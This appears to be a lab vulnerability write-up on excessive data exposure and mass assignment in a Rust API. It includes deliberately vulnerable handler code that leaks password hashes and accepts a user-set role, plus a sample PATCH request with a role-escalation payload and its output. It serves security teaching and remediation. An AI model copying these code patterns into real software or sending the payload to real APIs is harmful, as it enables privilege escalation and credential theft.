# V03 — Excessive Data Exposure & Mass Assignment

## Metadata

| Field              | Value                                        |
|--------------------|----------------------------------------------|
| **ID**             | V03                                          |
| **Title**          | Excessive Data Exposure & Mass Assignment    |
| **OWASP Mapping**  | API3:2023 — Broken Object Property Level Authorization |
| **Affected Endpoint(s)** | `GET /users/me`, `PATCH /users/me`    |
| **Severity**       | High (CVSS 8.1)                              |

## Description

Two related flaws exist in the user-profile endpoints:

1. **Excessive Data Exposure**: `GET /users/me` serializes the full `User` model, including `password_hash`, and returns it in the response body. Any authenticated user sees their own password hash, and combined with BOLA-style flaws, an attacker could obtain other users' hashes.

2. **Mass Assignment**: `PATCH /users/me` deserializes the entire request body into the User update without filtering fields. An attacker can include `"role": "admin"` in the request to escalate their own privileges from `user` to `admin`.

## Vulnerable Code Pattern

### (a) Excessive Data Exposure — password_hash in response

```rust
#[derive(sqlx::FromRow, Serialize)]
pub struct User {
    pub id: Uuid,
    pub email: String,
    pub display_name: String,
    pub password_hash: String,   // ← leaked to client
    pub role: String,
    pub created_at: DateTime<Utc>,
}

async fn get_me(
    State(pool): State<PgPool>,
    claims: Claims,
) -> Result<Json<User>, AppError> {
    let user = sqlx::query_as!(
        User,
        "SELECT * FROM users WHERE id = $1",
        claims.user_id()
    )
    .fetch_one(&pool)
    .await?;

    // BUG: returns full User including password_hash
    Ok(Json(user))
}
```

### (b) Mass Assignment — role escalation

```rust
#[derive(Deserialize)]
pub struct UpdateProfileRequest {
    pub display_name: Option<String>,
    pub role: Option<String>,   // ← should not be user-settable
}

async fn update_me(
    State(pool): State<PgPool>,
    claims: Claims,
    Json(body): Json<UpdateProfileRequest>,
) -> Result<Json<User>, AppError> {
    // BUG: blindly applies whatever fields the client sends, including role
    let user = sqlx::query_as!(
        User,
        "UPDATE users SET
            display_name = COALESCE($1, display_name),
            role = COALESCE($2, role)
         WHERE id = $3 RETURNING *",
        body.display_name,
        body.role,         // attacker sends "admin"
        claims.user_id()
    )
    .fetch_one(&pool)
    .await?;

    Ok(Json(user))
}
```

## Exploitation Steps

1. **Data exposure**: Eve logs in and calls `GET /users/me`. The response JSON contains her `password_hash` field.
2. **Mass assignment**: Eve sends `PATCH /users/me` with body `{"role": "admin"}`.
3. The server updates her role to `admin`.
4. Eve now has admin privileges and can access `GET /admin/users`, `DELETE /admin/users/{id}`, etc.
5. Eve can combine the leaked hash format knowledge with V02 (weak hashing) to crack other users' passwords.

## Expected PoC Output

```text
# Step 1: password_hash leaked
GET /users/me HTTP/1.1
Authorization: Bearer <eve_jwt>

HTTP/1.1 200 OK
{
  "id": "eve-uuid",
  "email": "eve@lab.local",
  "display_name": "Eve",
  "password_hash": "sha256$5e884898da2831...",  ← LEAKED
  "role": "user",
  "created_at": "2025-01-01T00:00:00Z"
}

# Step 2: role escalation
PATCH /users/me HTTP/1.1
Authorization: Bearer <eve_jwt>
Content-Type: application/json

{"role": "admin"}

HTTP/1.1 200 OK
{
  "id": "eve-uuid",
  "email": "eve@lab.local",
  "display_name": "Eve",
  "password_hash": "sha256$5e884898da2831...",
  "role": "admin",             ← ESCALATED
  "created_at": "2025-01-01T00:00:00Z"
}
```

## Root Cause Analysis

- **Data exposure**: The handler returns the raw database model (`User`) directly instead of a DTO (`UserPublic`) that excludes sensitive fields. No serialization filter or `#[serde(skip)]` on `password_hash`.
- **Mass assignment**: The `UpdateProfileRequest` DTO includes the `role` field, and the SQL update applies it unconditionally. There is no allow-list of modifiable fields and no server-side check that `role` must not change.

## Impact

- **Confidentiality**: Password hashes are exposed, enabling offline cracking (especially given V02's weak SHA-256 hashing).
- **Privilege escalation**: Any authenticated user can promote themselves to admin, gaining full control over the system (list all users, delete accounts, etc.).
- **Chain**: V03(b) → admin role → V05 admin endpoints → full system compromise.

## Fix Reference

→ See [F03 — Data Exposure Fix](../06-fixes/F03-data-exposure-fix.md)

## Exploit Script Reference

→ See [`scripts/exploits/e03-data-exposure.sh`](../../scripts/exploits/e03-data-exposure.sh)
